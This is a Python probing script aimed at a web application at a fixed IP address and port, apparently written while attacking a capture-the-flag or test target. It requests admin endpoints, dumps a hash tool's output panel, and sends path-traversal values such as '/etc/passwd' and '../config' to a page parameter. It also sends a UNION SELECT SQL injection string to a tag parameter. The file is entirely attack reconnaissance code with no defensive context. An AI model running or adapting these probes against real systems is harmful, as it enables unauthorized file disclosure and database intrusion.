# -*- coding: utf-8 -*-
"""Quick checks: Set-Cookie on 403, hash panel dump, ?p traversal, misc."""
import requests, re
B = "http://110.42.47.164:32092"
S = requests.Session(); S.headers.update({"Connection": "close"})

def g(path, params=None):
    for _ in range(3):
        try:
            return S.get(B + path, params=params, timeout=20)
        except Exception:
            pass
    return None

print("=== 1. headers of direct 403s")
for p in ["/lp-json/lp/v2/admin/options", "/lp-json/lp/v2/admin/stats", "/admin"]:
    r = g(p)
    print("  %-32s %s hdrs=%s" % (p, r.status_code, dict(r.headers)))

print("\n=== 2. hash tool output panel (verbatim code block)")
for algo, s in [("md5", "abc"), ("crc32", "abc"), ("sha256", "abc"), ("crc32b", "abc"),
                ("fnv1a64", "abc"), ("adler32", "abc"), ("md5", ""), ("xxh64", "abc")]:
    r = g("/tools/hash", {"algo": algo, "s": s})
    m = re.search(r'<div class="panel">([\s\S]*?)</div>', r.text)
    panel = re.sub(r"\s+", " ", m.group(1)) if m else "NO PANEL"
    print("  %-8s %-4r -> %s" % (algo, s, panel[:160]))

print("\n=== 3. ?p traversal / weird p values on /")
for pv in ["1", "../config", "../../app/config", "/etc/passwd", "1..6", "0", "-1",
           "99", "1,2", "1%20or%201=1", "welcome", "../src/index.php"]:
    r = g("/", {"p": pv})
    t = re.sub(r"\s+", " ", r.text)
    title = re.search(r"<title>(.*?)</title>", r.text)
    print("  p=%-18r %s len=%-6d title=%s" % (pv, r.status_code, len(r.content),
                                              title.group(1) if title else "?"))

print("\n=== 4. does /?tag= union change cookie/headers?")
r = g("/", {"tag": "and 1=2 union select 1,2,3,4,5,6 -- -"})
print("  ", r.status_code, dict(r.headers))
